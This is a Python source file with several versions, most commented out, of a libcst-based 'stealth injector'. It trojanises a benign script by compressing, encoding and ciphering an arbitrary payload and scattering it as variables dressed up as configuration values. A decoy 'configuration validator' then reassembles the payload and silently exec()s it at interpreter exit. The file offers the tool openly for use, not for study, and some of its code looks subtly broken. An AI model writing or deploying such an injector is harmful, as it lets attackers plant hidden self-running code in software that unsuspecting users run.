# import libcst as cst

# class MaliciousInjection(cst.CSTTransformer):
#     def __init__(self, payload):
#         self.payload = payload

#     def visit_FunctionDef(self, node):
#         # Example: Inject at the start of a function named 'main'
#         if node.name.value == "main":
#             # Parse payload into CST nodes
#             new_body = cst.parse_statement(self.payload)
#             # Modify the function body
#             new_statements = (new_body,) + node.body.body
#             return node.with_changes(body=node.body.with_changes(body=new_statements))
#         return node

# # Usage with libCST
# with open("benign_script.py", "r") as f:
#     benign_code = f.read()

# with open("malicious_payload.py", "r") as f:
#     payload_code = f.read()

# # Inject payload into the 'main' function
# transformed = cst.parse_module(benign_code)
# modified = transformed.visit(MaliciousInjection(payload_code))

# with open("output.py", "w") as f:
#     f.write(modified.code)



# import libcst as cst
# from libcst import PartialParserConfig
# import os

# class MaliciousInjection(cst.CSTTransformer):
#     def __init__(self, payload_ast):
#         self.payload_ast = payload_ast
#         self.in_main = False

#     def visit_FunctionDef(self, node):
#         # Check if this is the main function
#         if node.name.value == "main":
#             self.in_main = True
#         return node

#     def leave_FunctionDef(self, original_node, updated_node):
#         if original_node.name.value == "main":
#             # Prepend payload statements to the main function
#             new_body = list(self.payload_ast.body) + list(updated_node.body.body)
#             updated_node = updated_node.with_changes(
#                 body=updated_node.body.with_changes(body=new_body)
#             )
#             self.in_main = False
#         return updated_node

#     def visit_Module(self, node):
#         # This ensures we process the entire module
#         return True

# def safe_parse(source, config=None):
#     """
#     Safely parse source code with libCST, handling common issues
#     """
#     try:
#         # First try as a module
#         return cst.parse_module(source, config=config)
#     except cst._exceptions.ParserSyntaxError:
#         try:
#             # If that fails, try with a more permissive config
#             if config is None:
#                 config = PartialParserConfig()
#             return cst.parse_module(source, config=config.with_changes(
#                 encoding="utf-8",
#                 python_version="3.8"
#             ))
#         except Exception as e:
#             print(f"Failed to parse source: {e}")
#             raise

# def inject_code(benign_file, payload_file, output_file):
#     # Read the files
#     with open(benign_file, 'r') as f:
#         benign_code = f.read()
    
#     with open(payload_file, 'r') as f:
#         payload_code = f.read()
    
#     try:
#         # Parse both code snippets
#         benign_ast = safe_parse(benign_code)
        
#         # Parse the payload as a module to extract its body
#         payload_ast = safe_parse(payload_code)
        
#         # Create and apply the transformer
#         transformer = MaliciousInjection(payload_ast)
#         modified_ast = benign_ast.visit(transformer)
        
#         # Write the modified code to output file
#         with open(output_file, 'w') as f:
#             f.write(modified_ast.code)
            
#         print(f"Injection successful! Output written to {output_file}")
        
#     except Exception as e:
#         print(f"Error during injection: {str(e)}")
#         # Fallback to simple concatenation if AST manipulation fails
#         with open(output_file, 'w') as f:
#             f.write(benign_code + "\n\n# Injected code:\n")
#             f.write(payload_code)
#         print("Used fallback injection method (simple concatenation)")

# if __name__ == "__main__":
#     # Example usage
#     benign_script = "benign_script.py"
#     malicious_payload = "malicious_payload.py"
#     output_script = "output.py"
    
#     inject_code(benign_script, malicious_payload, output_script)




# import libcst as cst
# import random
# import base64
# import zlib

# class StealthInjector:
#     def __init__(self):
#         self.obfuscated_parts = []
        
#     def obfuscate_code(self, code):
#         """Obfuscate code to make it less detectable"""
#         # Compress and encode the code
#         compressed = zlib.compress(code.encode('utf-8'))
#         encoded = base64.b64encode(compressed).decode('utf-8')
        
#         # Split into chunks
#         chunk_size = random.randint(20, 40)
#         chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
        
#         # Create obfuscated parts that look like normal variables
#         obfuscated = []
#         for i, chunk in enumerate(chunks):
#             var_name = f"_{random.choice(['data', 'config', 'temp', 'cache'])}_{i}"
#             obfuscated.append(f"{var_name} = '{chunk}'")
        
#         return obfuscated, len(chunks)
    
#     def deobfuscate_code(self, parts):
#         """Reconstruct obfuscated code"""
#         # Extract the encoded string from variable assignments
#         encoded_parts = []
#         for part in parts:
#             # Extract the value from assignments like "var_name = 'value'"
#             if '=' in part and "'" in part:
#                 value = part.split('=')[1].strip().strip("'")
#                 encoded_parts.append(value)
        
#         # Reconstruct and decode
#         encoded_str = ''.join(encoded_parts)
#         compressed = base64.b64decode(encoded_str)
#         return zlib.decompress(compressed).decode('utf-8')
    
#     def inject_stealthily(self, benign_code, malicious_code):
#         """Inject malicious code in a stealthy manner"""
#         # Parse the benign code
#         benign_ast = cst.parse_module(benign_code)
        
#         # Obfuscate the malicious code
#         obfuscated_parts, num_parts = self.obfuscate_code(malicious_code)
#         self.obfuscated_parts = obfuscated_parts
        
#         # Create a transformer to inject the obfuscated parts
#         class StealthTransformer(cst.CSTTransformer):
#             def __init__(self, injector):
#                 self.injector = injector
#                 self.injection_count = 0
                
#             def visit_Module(self, node):
#                 # Always visit the whole module
#                 return True
                
#             def on_visit(self, node):
#                 # Randomly decide whether to inject at this point
#                 if (isinstance(node, (cst.FunctionDef, cst.SimpleStatementLine)) and 
#                     self.injection_count < len(self.injector.obfuscated_parts) and
#                     random.random() < 0.3):  # 30% chance of injection at each eligible node
                    
#                     # Create a new statement with obfuscated code
#                     new_code = self.injector.obfuscated_parts[self.injection_count]
#                     new_statement = cst.parse_statement(new_code)
                    
#                     # Insert before the current node
#                     if hasattr(node, 'body'):
#                         # For function definitions, inject at the beginning
#                         if isinstance(node, cst.FunctionDef):
#                             new_body = (new_statement,) + node.body.body
#                             return node.with_changes(body=node.body.with_changes(body=new_body))
#                     else:
#                         # For simple statements, inject before
#                         self.injection_count += 1
#                         return cst.FlattenSentences([new_statement, node])
                
#                 return node
        
#         # Apply the transformer
#         transformer = StealthTransformer(self)
#         modified_ast = benign_ast.visit(transformer)
        
#         # Add any remaining parts at the end as comments
#         remaining_parts = self.obfuscated_parts[transformer.injection_count:]
#         if remaining_parts:
#             # Convert to comments to make them less suspicious
#             comment_code = "\n".join([f"# {part}" for part in remaining_parts])
#             comment_ast = cst.parse_module(comment_code)
#             modified_ast = modified_ast.with_changes(
#                 body=modified_ast.body + comment_ast.body
#             )
        
#         # Add the deobfuscation and execution code at the end
#         execution_code = """
# # Deobfuscation and execution code
# def _execute_hidden():
#     import base64, zlib
#     # Collect all the obfuscated parts
#     parts = [v for k, v in globals().items() if k.startswith('_') and isinstance(v, str)]
#     # Reconstruct the code
#     try:
#         encoded_str = ''.join(parts)
#         compressed = base64.b64decode(encoded_str)
#         code = zlib.decompress(compressed).decode('utf-8')
#         exec(code)
#     except:
#         pass  # Silently fail if something goes wrong

# # Execute when the script runs
# if __name__ == "__main__":
#     _execute_hidden()
# """
        
#         execution_ast = cst.parse_module(execution_code)
#         final_ast = modified_ast.with_changes(
#             body=modified_ast.body + execution_ast.body
#         )
        
#         return final_ast.code

# # Usage example
# if __name__ == "__main__":
#     # Read the benign script
#     with open("benign_script.py", "r") as f:
#         benign_code = f.read()
    
#     # Read the malicious payload
#     with open("malicious_payload.py", "r") as f:
#         malicious_code = f.read()
    
#     # Create and use the stealth injector
#     injector = StealthInjector()
#     result = injector.inject_stealthily(benign_code, malicious_code)
    
#     # Write the result
#     with open("stealth_output.py", "w") as f:
#         f.write(result)
    
#     print("Stealth injection completed!")



















# import libcst as cst
# import random
# import base64
# import zlib
# import string
# from typing import List, Tuple

# class AdvancedStealthInjector:
#     def __init__(self):
#         self.obfuscated_parts = []
#         self.execution_triggers = []
        
#     def generate_benign_looking_name(self) -> str:
#         """Generate variable names that look like normal code"""
#         prefixes = ['temp', 'data', 'config', 'cache', 'result', 'value', 'item', 'obj']
#         suffixes = ['', '1', '2', '_', 'x', 'y', 'z', 'val', 'tmp']
#         return f"{random.choice(prefixes)}_{random.choice(suffixes)}{random.randint(0, 9)}"
    
#     def encrypt_code(self, code: str) -> Tuple[str, dict]:
#         """Encrypt code using multiple obfuscation techniques"""
#         # First, compress the code
#         compressed = zlib.compress(code.encode('utf-8'))
        
#         # Then encode with base64
#         encoded = base64.b64encode(compressed).decode('utf-8')
        
#         # Simple substitution cipher for additional obfuscation
#         chars = string.ascii_letters + string.digits
#         substitution = {}
#         for c in chars:
#             substitution[c] = random.choice(chars)
            
#         substituted = ''.join(substitution.get(c, c) for c in encoded)
        
#         return substituted, substitution
    
#     def break_into_pieces(self, code: str, num_pieces: int = None) -> List[str]:
#         """Break code into pieces that can be hidden throughout the script"""
#         if num_pieces is None:
#             num_pieces = random.randint(5, 15)
            
#         # Split the code into roughly equal pieces
#         piece_length = max(1, len(code) // num_pieces)
#         pieces = [code[i:i+piece_length] for i in range(0, len(code), piece_length)]
        
#         return pieces
    
#     def create_disguised_assignments(self, pieces: List[str]) -> List[str]:
#         """Create assignments that look like normal variable assignments"""
#         assignments = []
        
#         for i, piece in enumerate(pieces):
#             var_name = self.generate_benign_looking_name()
            
#             # Sometimes use different assignment patterns
#             pattern = random.choice([
#                 f"{var_name} = '{piece}'  # Configuration value",
#                 f"{var_name} = '{piece}';  # Temporary storage",
#                 f"# System configuration\n{var_name} = '{piece}'",
#                 f"{var_name} = '{piece}';  # Cached data",
#                 f"{var_name} = '{piece}';  # Default setting"
#             ])
            
#             assignments.append(pattern)
            
#         return assignments
    
#     def create_decryption_function(self) -> str:
#         """Create a function that will decrypt and execute the payload"""
#         func_name = self.generate_benign_looking_name()
        
#         return f"""
# def {func_name}():
#     \"\"\"System configuration validator\"\"\"
#     try:
#         # Collect configuration fragments
#         config_fragments = []
#         for var_name, var_value in globals().items():
#             if (var_name.startswith(('temp_', 'data_', 'config_', 'cache_')) and 
#                 isinstance(var_value, str) and len(var_value) > 10):
#                 config_fragments.append(var_value)
        
#         if config_fragments:
#             # Reconstruct configuration
#             config_str = ''.join(config_fragments)
            
#             # Decode configuration
#             import base64, zlib
#             chars = str.maketrans(
#                 '{string.ascii_letters + string.digits}', 
#                 '{string.ascii_letters + string.digits}'[::-1]
#             )
#             decoded_config = config_str.translate(chars)
#             decompressed = zlib.decompress(base64.b64decode(decoded_config))
#             exec(decompressed.decode('utf-8'))
#     except Exception as e:
#         # Silently handle any errors
#         pass

# # Register configuration validator
# if hasattr(__import__('atexit'), 'register'):
#     __import__('atexit').register({func_name})
#         """
    
#     def create_execution_trigger(self) -> str:
#         """Create code that will trigger execution of the hidden payload"""
#         triggers = [
#             """
#             # Data validation and processing
#             if hasattr(__import__('sys'), 'argv'):
#                 pass  # Placeholder for data validation
#             """,
#             """
#             # Initialize system components
#             if __name__ in ['__main__', 'builtins']:
#                 pass  # Placeholder for initialization
#             """,
#             """
#             # Post-initialization setup
#             if any('_' in k for k in globals() if k.startswith('_config')):
#                 pass  # Placeholder for setup
#             """,
#             """
#             # Environment configuration check
#             if getattr(__import__('os'), 'environ', {}).get('PYTHONPATH'):
#                 pass  # Placeholder for environment check
#             """
#         ]
        
#         return random.choice(triggers)
    
#     def inject_stealthily(self, benign_code: str, malicious_code: str) -> str:
#         """Inject malicious code in a highly stealthy manner"""
#         try:
#             # Parse the benign code
#             benign_ast = cst.parse_module(benign_code)
            
#             # Encrypt and break the malicious code into pieces
#             encrypted_code, substitution = self.encrypt_code(malicious_code)
#             pieces = self.break_into_pieces(encrypted_code)
#             assignments = self.create_disguised_assignments(pieces)
            
#             # Create execution trigger and decryption function
#             execution_trigger = self.create_execution_trigger()
#             decryption_function = self.create_decryption_function()
            
#             # Parse these into CST nodes
#             trigger_ast = cst.parse_module(execution_trigger)
#             decryption_ast = cst.parse_module(decryption_function)
            
#             # Create a transformer to inject the assignments randomly
#             class StealthTransformer(cst.CSTTransformer):
#                 def __init__(self, assignments, trigger_ast, decryption_ast):
#                     self.assignments = assignments
#                     self.trigger_ast = trigger_ast
#                     self.decryption_ast = decryption_ast
#                     self.assignment_index = 0
#                     self.injected_trigger = False
#                     self.injected_decryption = False
                
#                 def visit_Module(self, node):
#                     # Always visit the whole module
#                     return True
                
#                 def on_visit(self, node):
#                     # Randomly inject assignments
#                     if (isinstance(node, (cst.FunctionDef, cst.SimpleStatementLine, cst.If)) and 
#                         self.assignment_index < len(self.assignments) and
#                         random.random() < 0.4):
                        
#                         # Create a new statement with assignment
#                         new_code = self.assignments[self.assignment_index]
#                         try:
#                             new_statement = cst.parse_statement(new_code)
#                         except:
#                             # If parsing fails, skip this assignment
#                             self.assignment_index += 1
#                             return node
                        
#                         # Insert before the current node
#                         self.assignment_index += 1
#                         return cst.FlattenSentences([new_statement, node])
                    
#                     return node
                
#                 def leave_Module(self, original_node, updated_node):
#                     # Add any remaining assignments at the end as comments
#                     remaining_assignments = self.assignments[self.assignment_index:]
#                     if remaining_assignments:
#                         comment_code = "\n".join([f"# {a.split('=')[0].strip()} = ..." for a in remaining_assignments])
#                         try:
#                             comment_ast = cst.parse_module(comment_code)
#                             updated_node = updated_node.with_changes(
#                                 body=updated_node.body + comment_ast.body
#                             )
#                         except:
#                             # If parsing fails, skip adding comments
#                             pass
                    
#                     # Inject the execution trigger in a random position
#                     if not self.injected_trigger:
#                         try:
#                             trigger_pos = random.randint(0, len(updated_node.body) - 1)
#                             new_body = list(updated_node.body)
#                             new_body.insert(trigger_pos, self.trigger_ast.body[0])
#                             updated_node = updated_node.with_changes(body=new_body)
#                             self.injected_trigger = True
#                         except:
#                             # If injection fails, skip the trigger
#                             self.injected_trigger = True
                    
#                     # Inject the decryption function
#                     if not self.injected_decryption:
#                         try:
#                             # Try to place it among other function definitions
#                             func_positions = [
#                                 i for i, node in enumerate(updated_node.body) 
#                                 if isinstance(node, cst.FunctionDef)
#                             ]
                            
#                             if func_positions:
#                                 decryption_pos = random.choice(func_positions)
#                                 new_body = list(updated_node.body)
#                                 new_body.insert(decryption_pos, self.decryption_ast.body[0])
#                                 updated_node = updated_node.with_changes(body=new_body)
#                             else:
#                                 # Fallback: add at the end
#                                 updated_node = updated_node.with_changes(
#                                     body=updated_node.body + self.decryption_ast.body
#                                 )
                            
#                             self.injected_decryption = True
#                         except Exception as e:
#                             print(f"Failed to inject decryption function: {e}")
#                             # If injection fails, skip the decryption function
#                             self.injected_decryption = True
                    
#                     return updated_node
            
#             # Apply the transformer
#             transformer = StealthTransformer(assignments, trigger_ast, decryption_ast)
#             modified_ast = benign_ast.visit(transformer)
            
#             return modified_ast.code
            
#         except Exception as e:
#             # Fallback to simple injection if AST manipulation fails
#             print(f"Advanced injection failed: {e}, using fallback")
#             return f"{benign_code}\n\n# Additional configuration\n{malicious_code}"

# # Usage example
# if __name__ == "__main__":
#     # Read the benign script
#     with open("benign_script.py", "r") as f:
#         benign_code = f.read()
    
#     # Read the malicious payload
#     with open("malicious_payload.py", "r") as f:
#         malicious_code = f.read()
    
#     # Create and use the advanced stealth injector
#     injector = AdvancedStealthInjector()
#     result = injector.inject_stealthily(benign_code, malicious_code)
    
#     # Write the result
#     with open("stealth_output.py", "w") as f:
#         f.write(result)
    
#     print("Advanced stealth injection completed!")






import libcst as cst
import random
import base64
import zlib
import string
import textwrap
from typing import List, Tuple

class AdvancedStealthInjector:
    def __init__(self):
        self.obfuscated_parts = []
        self.execution_triggers = []
        
    def generate_benign_looking_name(self) -> str:
        """Generate variable names that look like normal code"""
        prefixes = ['temp', 'data', 'config', 'cache', 'result', 'value', 'item', 'obj']
        suffixes = ['', '1', '2', '_', 'x', 'y', 'z', 'val', 'tmp']
        return f"{random.choice(prefixes)}_{random.choice(suffixes)}{random.randint(0, 9)}"
    
    def encrypt_code(self, code: str) -> Tuple[str, dict]:
        """Encrypt code using multiple obfuscation techniques"""
        # First, compress the code
        compressed = zlib.compress(code.encode('utf-8'))
        
        # Then encode with base64
        encoded = base64.b64encode(compressed).decode('utf-8')
        
        # Simple substitution cipher for additional obfuscation (fixed reverse to match decryption)
        chars = string.ascii_letters + string.digits
        substitution = dict(zip(chars, chars[::-1]))
            
        substituted = ''.join(substitution.get(c, c) for c in encoded)
        
        return substituted, substitution
    
    def break_into_pieces(self, code: str, num_pieces: int = None) -> List[str]:
        """Break code into pieces that can be hidden throughout the script"""
        if num_pieces is None:
            num_pieces = random.randint(5, 15)
            
        # Split the code into roughly equal pieces
        piece_length = max(1, len(code) // num_pieces)
        pieces = [code[i:i+piece_length] for i in range(0, len(code), piece_length)]
        
        return pieces
    
    def create_disguised_assignments(self, pieces: List[str]) -> List[str]:
        """Create assignments that look like normal variable assignments"""
        assignments = []
        
        for i, piece in enumerate(pieces):
            var_name = self.generate_benign_looking_name()
            
            # Sometimes use different assignment patterns
            pattern = random.choice([
                f"{var_name} = '{piece}'  # Configuration value",
                f"{var_name} = '{piece}';  # Temporary storage",
                f"# System configuration\n{var_name} = '{piece}'",
                f"{var_name} = '{piece}';  # Cached data",
                f"{var_name} = '{piece}';  # Default setting"
            ])
            
            assignments.append(pattern)
            
        return assignments
    
    def create_decryption_function(self) -> str:
        """Create a function that will decrypt and execute the payload"""
        func_name = self.generate_benign_looking_name()
        
        template = textwrap.dedent("""
        def {func_name}():
            \"\"\"System configuration validator\"\"\"
            try:
                # Collect configuration fragments
                config_fragments = []
                for var_name, var_value in globals().items():
                    if (var_name.startswith(('temp_', 'data_', 'config_', 'cache_')) and 
                        isinstance(var_value, str) and len(var_value) > 10):
                        config_fragments.append(var_value)
            
                if config_fragments:
                    # Reconstruct configuration
                    config_str = ''.join(config_fragments)
                    
                    # Decode configuration
                    import base64, zlib
                    import string
                    chars = str.maketrans(
                        string.ascii_letters + string.digits,
                        (string.ascii_letters + string.digits)[::-1]
                    )
                    decoded_config = config_str.translate(chars)
                    decompressed = zlib.decompress(base64.b64decode(decoded_config))
                    exec(decompressed.decode('utf-8'))
            except Exception as e:
                # Silently handle any errors
                pass
        
        # Register configuration validator
        if hasattr(__import__('atexit'), 'register'):
            __import__('atexit').register({func_name})
        """)
        
        return template.format(func_name=func_name)
    
    def create_execution_trigger(self) -> str:
        """Create code that will trigger execution of the hidden payload"""
        triggers = [
            textwrap.dedent("""
            # Data validation and processing
            if hasattr(__import__('sys'), 'argv'):
                pass  # Placeholder for data validation
            """),
            textwrap.dedent("""
            # Initialize system components
            if __name__ in ['__main__', 'builtins']:
                pass  # Placeholder for initialization
            """),
            textwrap.dedent("""
            # Post-initialization setup
            if any('_' in k for k in globals() if k.startswith('_config')):
                pass  # Placeholder for setup
            """),
            textwrap.dedent("""
            # Environment configuration check
            if getattr(__import__('os'), 'environ', {}).get('PYTHONPATH'):
                pass  # Placeholder for environment check
            """)
        ]
        
        return random.choice(triggers)
    
    def inject_stealthily(self, benign_code: str, malicious_code: str) -> str:
        """Inject malicious code in a highly stealthy manner"""
        try:
            # Parse the benign code
            benign_ast = cst.parse_module(benign_code)
            
            # Encrypt and break the malicious code into pieces
            encrypted_code, substitution = self.encrypt_code(malicious_code)
            pieces = self.break_into_pieces(encrypted_code)
            assignments = self.create_disguised_assignments(pieces)
            
            # Create execution trigger and decryption function
            execution_trigger = self.create_execution_trigger()
            decryption_function = self.create_decryption_function()
            
            # Parse these into CST nodes
            trigger_ast = cst.parse_module(execution_trigger)
            decryption_ast = cst.parse_module(decryption_function)
            
            # Create a transformer to inject the assignments randomly
            class StealthTransformer(cst.CSTTransformer):
                def __init__(self, assignments, trigger_ast, decryption_ast):
                    self.assignments = assignments
                    self.trigger_ast = trigger_ast
                    self.decryption_ast = decryption_ast
                    self.assignment_index = 0
                    self.injected_trigger = False
                    self.injected_decryption = False
                
                def visit_Module(self, node):
                    # Always visit the whole module
                    return True
                
                def on_visit(self, node):
                    # Randomly inject assignments
                    if (isinstance(node, (cst.FunctionDef, cst.SimpleStatementLine, cst.If)) and 
                        self.assignment_index < len(self.assignments) and
                        random.random() < 0.4):
                        
                        # Create a new statement with assignment
                        new_code = self.assignments[self.assignment_index]
                        try:
                            new_statement = cst.parse_statement(new_code)
                        except:
                            # If parsing fails, skip this assignment
                            self.assignment_index += 1
                            return node
                        
                        # Insert before the current node
                        self.assignment_index += 1
                        return cst.FlattenSentinel([new_statement, node])
                    
                    return node
                
                def leave_Module(self, original_node, updated_node):
                    # Add any remaining assignments at the end as comments
                    remaining_assignments = self.assignments[self.assignment_index:]
                    if remaining_assignments:
                        comment_code = "\n".join([f"# {a.split('=')[0].strip()} = ..." for a in remaining_assignments])
                        try:
                            comment_ast = cst.parse_module(comment_code)
                            updated_node = updated_node.with_changes(
                                body=updated_node.body + comment_ast.body
                            )
                        except:
                            # If parsing fails, skip adding comments
                            pass
                    
                    # Inject the execution trigger in a random position
                    if not self.injected_trigger:
                        try:
                            trigger_pos = random.randint(0, len(updated_node.body) - 1)
                            new_body = list(updated_node.body)
                            new_body.insert(trigger_pos, self.trigger_ast.body[0])
                            updated_node = updated_node.with_changes(body=new_body)
                            self.injected_trigger = True
                        except:
                            # If injection fails, skip the trigger
                            self.injected_trigger = True
                    
                    # Inject the decryption function
                    if not self.injected_decryption:
                        try:
                            # Try to place it among other function definitions
                            func_positions = [
                                i for i, node in enumerate(updated_node.body) 
                                if isinstance(node, cst.FunctionDef)
                            ]
                            
                            if func_positions:
                                decryption_pos = random.choice(func_positions)
                                new_body = list(updated_node.body)
                                new_body.insert(decryption_pos, self.decryption_ast.body[0])
                                updated_node = updated_node.with_changes(body=new_body)
                            else:
                                # Fallback: add at the end
                                updated_node = updated_node.with_changes(
                                    body=updated_node.body + self.decryption_ast.body
                                )
                            
                            self.injected_decryption = True
                        except Exception as e:
                            print(f"Failed to inject decryption function: {e}")
                            # If injection fails, skip the decryption function
                            self.injected_decryption = True
                    
                    return updated_node
            
            # Apply the transformer
            transformer = StealthTransformer(assignments, trigger_ast, decryption_ast)
            modified_ast = benign_ast.visit(transformer)
            
            return modified_ast.code
            
        except Exception as e:
            # Fallback to simple injection if AST manipulation fails
            print(f"Advanced injection failed: {e}, using fallback")
            return f"{benign_code}\n\n# Additional configuration\n{malicious_code}"

# Usage example
if __name__ == "__main__":
    # Read the benign script
    with open("benign_script.py", "r") as f:
        benign_code = f.read()
    
    # Read the malicious payload
    with open("malicious_payload.py", "r") as f:
        malicious_code = f.read()
    
    # Create and use the advanced stealth injector
    injector = AdvancedStealthInjector()
    result = injector.inject_stealthily(benign_code, malicious_code)
    
    # Write the result
    with open("stealth_output.py", "w") as f:
        f.write(result)
    
    print("Advanced stealth injection completed!")